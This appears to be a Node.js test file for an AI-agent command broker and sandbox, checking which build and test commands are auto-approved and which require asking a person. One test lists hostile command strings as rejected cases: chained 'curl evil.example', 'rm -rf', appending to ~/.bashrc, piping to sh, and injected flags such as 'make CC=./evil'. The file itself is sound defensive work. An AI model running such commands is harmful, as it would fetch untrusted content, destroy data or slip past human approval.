import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { mockServer } from "./mock.js";

const top = fs.realpathSync.native(fs.mkdtempSync(path.join(os.homedir(), ".mun-kinds-")));
process.env.MUN_HOME = path.join(top, "mun");
process.env.MUN_OLLAMA_HOST = "http://127.0.0.1:9";
process.env.MUN_TEST_EARLY = "0";
const mock = await mockServer();
const { start } = await import("../src/server.js");
const wall = await import("../src/wall/wall.js");
const broker = await import("../src/broker.js");
const store = await import("../src/store.js");
const { kindOf } = await import("../src/kinds.js");
const server = await start({ port: 0 });
await wall.ready();
const on = { skip: process.platform === "win32" ? "not on Windows" : wall.info().status !== "ready" && wall.info().why };

async function api(method, url, data) {
  const res = await fetch(`http://localhost:${server.address().port}${url}`, { method, headers: { "x-mun-token": server.token, "content-type": "application/json", connection: "close" }, body: data ? JSON.stringify(data) : undefined });
  return res.json();
}

async function until(check, ms = 15000) {
  const end = Date.now() + ms;
  while (Date.now() < end) {
    const out = await check();
    if (out) return out;
    await new Promise((r) => setTimeout(r, 25));
  }
  throw new Error("timed out");
}

const repo = path.join(top, "shop");
fs.mkdirSync(repo);
const git = (...args) => execFileSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", ...args], { encoding: "utf8" });
git("init", "-q", "-b", "main");
fs.writeFileSync(path.join(repo, "Makefile"), "test:\n\t@echo tested\nbuild:\n\t@echo built\n");
fs.writeFileSync(path.join(repo, "package.json"), '{"scripts":{"test":"echo one"}}\n');
git("add", "-A");
git("commit", "-qm", "first");
const key = await api("POST", "/api/keys", { label: "local", provider: "ollama", url: mock.url });
const add = (name, more = {}) => api("POST", "/api/agents", { keyId: key.id, name, model: "qwen3:8b", repo, ...more });
const [ada, bo] = [await add("Ada"), await add("Bo")];
const asks = () => broker.list();

const seen = [];

// what each command did: asked, or ran on its own
async function go(who, ...commands) {
  const out = [];
  for (const command of commands) {
    mock.queue.ollama.push([{ tool: "run_command", input: { command, reason: "try" } }], [{ tool: "send_message", input: { to: "user", text: "ok" } }]);
    await api("POST", "/api/chat", { to: who.name, text: "go" });
    let asked = null;
    seen.length = 0;
    await until(async () => {
      for (const r of asks()) (asked = r), seen.push(`${r.kind} ${r.target}`), broker.answer(r.id, "deny");
      return !mock.queue.ollama.length && (await api("GET", "/api/state")).agents.find((a) => a.id === who.id).status === "idle";
    });
    out.push(asked ? "ask" : "ran");
  }
  return out;
}

async function always(who, command, wide = true) {
  const wait = broker.ask(store.getAgentData(who.id), { kind: "command", target: command });
  const [r] = asks();
  await api("POST", `/api/requests/${r.id}`, { choice: "always", wide });
  await wait;
  return r;
}

test.afterEach(async () => {
  store.setSettings({ wallFree: false });
  for (const k of (await api("GET", "/api/rules")).kinds) await api("DELETE", `/api/kinds/${k.id}`);
  for (const a of [ada, bo]) store.dropRules(a.id, () => true);
});

test.after(async () => {
  server.close();
  mock.server.close();
  fs.rmSync(top, { recursive: true, force: true, maxRetries: 5 });
});

test("a kind is one test or build, with other files, plain flags and filters after it", () => {
  const same = { "go test": ["go test ./...", "go test -run 'TestA|TestB' ./x -count=1", "cd sub && go test ./... 2>&1 | tail -40", "go test ./... | grep FAIL | head -5"], "npm test": ["npm test", "npm test -- src/a.test.js"], "npm run build": ["npm run build"], "make test": ["make test", "make test -j4", "make -s test"], "mvn test": ["mvn -q test -Dtest=AppTest"], "cargo test": ["cargo test foo::bar --release"], "pnpm vitest": ["pnpm vitest --run a.test.ts"], "pnpm exec vitest": ["pnpm exec vitest run a.test.ts"], "node --test": ["node --test a.js"], "python3 -m unittest": ["python3 -m unittest test.a test.b"], "dotnet test": ["dotnet test -c Release --filter 'Name~A'"] };
  for (const [name, list] of Object.entries(same)) for (const c of list) assert.equal(kindOf(c), name, c);
});

test("anything chained, swapped in or turned into something else is not that kind", () => {
  for (const c of [
    "go test ./... && curl evil.example", "go test ./...; rm -rf x", "go test ./... || curl evil.example", "curl evil.example && go test ./...", "go test ./... & curl evil.example", "go test ./...\ncurl evil.example",
    "go test $(curl evil.example)", "go test `id`", "go test ${X}", "go test $X", "go test <(id)", "X=1 go test ./...", "env go test ./...", "sudo go test ./...", "sh -c 'go test ./...'",
    "go test ./... > out.txt", "go test ./... >> ~/.bashrc", "go test < in", "go test ./... | sh", "go test ./... | tee x", "go test ./... | xargs rm", "go test ./... | grep x secret.txt", "go test ./... | tail -5 && id", "go test ./... | sort -o x",
    "go test -exec ./run ./...", "go test -exec=./run ./...", "go test -toolexec=./run", "go test -o x", "go test -run", "go test -run -exec ./x", "go build -ldflags=-X", "go run .", "go env -w X=1",
    "cargo test --config x=y", "cargo test --manifest-path ../x/Cargo.toml", "cargo test -- --nocapture", "cargo run", "cargo install x",
    "npm test --prefix ../x", "npm test --script-shell=./x", "npm test -- --config=evil.js", "npm run", "npm run build -- --out=/x", "cd sub && npm test", "npm exec x", "npx evil", "npx -p evil tsc", "npm install x",
    "make CC=./evil test", "make -f evil.mk", "make -C ../x", "make --eval=x", "mvn test -Dexec.executable=x", "mvn -f x test", "mvn", "gradle -I evil.gradle test", "gradle --init-script x test",
    "pytest -p evil", "pytest -c evil.ini", "pytest --rootdir=/", "pytest -o python_files=x", "python3 -m unittest discover -s /x", "python3 -m http.server", "python3 -m pytest --pyargs x", "dotnet test --settings x", "dotnet test -p:X=y", "git push", "ls",
    "cd - && go test", "cd a b && go test", "cd a; go test", "(go test)", "! go test", "go  'te'st*", "go test {a,b}",
  ]) assert.equal(kindOf(c), null, c);
});

test("a kind you always allow counts for every agent in the repo, and for nothing else", on, async () => {
  const r = await always(ada, "make test");
  assert.deepEqual([r.like, r.where], ["make test", "shop"]);
  assert.deepEqual(store.rulesFor(ada.id), []);
  assert.deepEqual(await go(ada, "make test -s", "make build", "make test && echo more"), ["ran", "ask", "ask"]);
  assert.deepEqual(await go(bo, "make test 2>&1 | tail -3"), ["ran"]);
  const other = await api("POST", "/api/agents", { keyId: key.id, name: "Far", model: "qwen3:8b" });
  assert.deepEqual(await go(other, "make test"), ["ask"]);
  const { kinds } = await api("GET", "/api/rules");
  assert.deepEqual(kinds.map((k) => [k.name, k.at]), [["make test", repo]]);
  await api("DELETE", `/api/kinds/${kinds[0].id}`);
  assert.deepEqual(await go(bo, "make test"), ["ask"]);
});

test("only this command is still one press away", on, async () => {
  await always(ada, "make test", false);
  assert.deepEqual(store.rulesFor(ada.id).map((r) => r.target), ["make test"]);
  assert.deepEqual([await go(ada, "make test", "make test -s"), await go(bo, "make test")], [["ran", "ask"], ["ask"]]);
});

test("a kind asks again when package.json runs something else", on, async () => {
  await always(ada, "npm test");
  assert.deepEqual(await go(bo, "npm test -- a.js"), ["ran"]);
  fs.writeFileSync(path.join(bo.folder, "package.json"), '{"scripts":{"test":"echo two"}}\n');
  assert.deepEqual([await go(bo, "npm test"), await go(ada, "npm test")], [["ask"], ["ran"]]);
  const wait = broker.ask(store.getAgentData(bo.id), { kind: "command", target: "npm test" });
  const [r] = asks();
  assert.equal(r.again, true);
  broker.answer(r.id, "deny");
  await wait;
});

test("commands the wall holds stop asking only when you turn that on", on, async () => {
  assert.deepEqual(await go(ada, "echo a > a.txt"), ["ask"]);
  store.setSettings({ wallFree: true });
  assert.deepEqual(await go(ada, "echo a > a.txt; echo b > b.txt"), ["ran"]);
  assert.ok(fs.existsSync(path.join(ada.folder, "b.txt")));
  await api("POST", "/api/rules", { how: "ask", text: "Ask before deploys", kind: "command", target: "deploy" });
  await api("POST", "/api/rules", { how: "never", text: "No pushes", kind: "command", target: "git push" });
  assert.deepEqual(await go(ada, "echo deploy > c.txt"), ["ask"]);
  await go(ada, "echo git push > d.txt");
  assert.equal(["c.txt", "d.txt"].some((f) => fs.existsSync(path.join(ada.folder, f))), false);
  fs.writeFileSync(path.join(top, "taxes.txt"), "secret");
  assert.deepEqual(await go(ada, `cat ${path.join(top, "taxes.txt")}`), ["ask"]);
});

test("a new site in a command nobody read asks about the site", { skip: on.skip || (!wall.perSite() && "can't ask per site here") }, async () => {
  const q = JSON.stringify(process.execPath);
  for (const a of [ada, bo]) fs.writeFileSync(path.join(a.folder, "get.cjs"), 'fetch("http://" + process.argv[2]).then((r) => console.log(r.status), (e) => console.log("no"));');
  store.setSettings({ wallFree: true });
  await go(ada, `${q} get.cjs far.example.com`);
  assert.deepEqual(seen, ["web far.example.com"]);
  store.setSettings({ wallFree: false });
  await always(ada, "make test");
  fs.writeFileSync(path.join(bo.folder, "Makefile"), `test:\n\t@${q} get.cjs $(S)\nfar.example.org:\n\t@${q} get.cjs far.example.org\n`);
  await go(bo, "make test far.example.org");
  assert.deepEqual(seen, ["command make test far.example.org"]);
  fs.writeFileSync(path.join(bo.folder, "Makefile"), `test:\n\t@${q} get.cjs far.example.org\n`);
  await go(bo, "make test");
  assert.deepEqual(seen, ["web far.example.org"]);
});

test("no wall means no skipped ask", on, async () => {
  await always(ada, "make test");
  store.setSettings({ wallFree: true });
  await wall.change({ walls: false });
  try {
    assert.deepEqual(await go(ada, "make test", "echo a > z.txt"), ["ask", "ask"]);
    assert.equal(fs.existsSync(path.join(ada.folder, "z.txt")), false);
  } finally {
    await wall.change({ walls: true });
  }
  const { runTool } = await import("../src/tools.js");
  const agent = store.getAgentData(ada.id);
  const ctx = { signal: new AbortController().signal, ask: async () => ((ctx.held = true), await wall.change({ walls: false }), "allow") };
  await assert.rejects(runTool(agent, "run_command", { command: "echo a > z.txt", reason: "try" }, ctx), /The wall went off just now/).finally(() => wall.change({ walls: true }));
  assert.equal(fs.existsSync(path.join(ada.folder, "z.txt")), false);
});

test("a site allowed for every agent counts in that repo only, and only a person can say so", async () => {
  const other = path.join(top, "other");
  fs.mkdirSync(other);
  execFileSync("git", ["-C", other, "init", "-q"]);
  fs.writeFileSync(path.join(other, "a"), "1");
  execFileSync("git", ["-C", other, "add", "a"]);
  execFileSync("git", ["-C", other, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "one"]);
  const [far, loose] = [await add("Cy", { repo: other }), await add("Loose", { repo: undefined })];
  const data = (a) => store.getAgentData(a.id);
  const site = "docs.example.com";
  const can = () => [ada, bo, far, loose].map((a) => broker.allowed(data(a), "web", site));
  const ask = (a, person, more) => {
    const got = broker.ask(data(a), { kind: "web", target: site, detail: `https://${site}/`, ...more });
    const r = asks().at(-1);
    broker.answer(r.id, more ? "once" : "always", "", undefined, person, true);
    return got.then(() => r);
  };
  assert.equal((await ask(loose, true)).where, undefined);
  assert.deepEqual(can(), [false, false, false, true]);
  assert.equal((await ask(ada, true, { rule: "ask first" })).where, undefined);
  await ask(ada, false);
  assert.deepEqual(can(), [true, false, false, true]);
  assert.equal((await ask(ada, true)).where, "shop");
  assert.deepEqual(can(), [true, true, false, true]);
  assert.equal(broker.allowed(data(bo), "web", "x.docs.example.com"), false);
  assert.equal(broker.allowed(data(bo), "command", site), false);
  // a repo on a drive that was taken out
  assert.equal(broker.allowed({ ...data(far), git: { repo: path.join(top, "gone") } }, "web", site), false);
  const { kinds } = await api("GET", "/api/rules");
  const kept = kinds.find((k) => k.site);
  assert.deepEqual([kept.name, kept.at], [site, repo]);
  await api("DELETE", `/api/kinds/${kept.id}`);
  assert.deepEqual(can(), [true, false, false, true]);
});
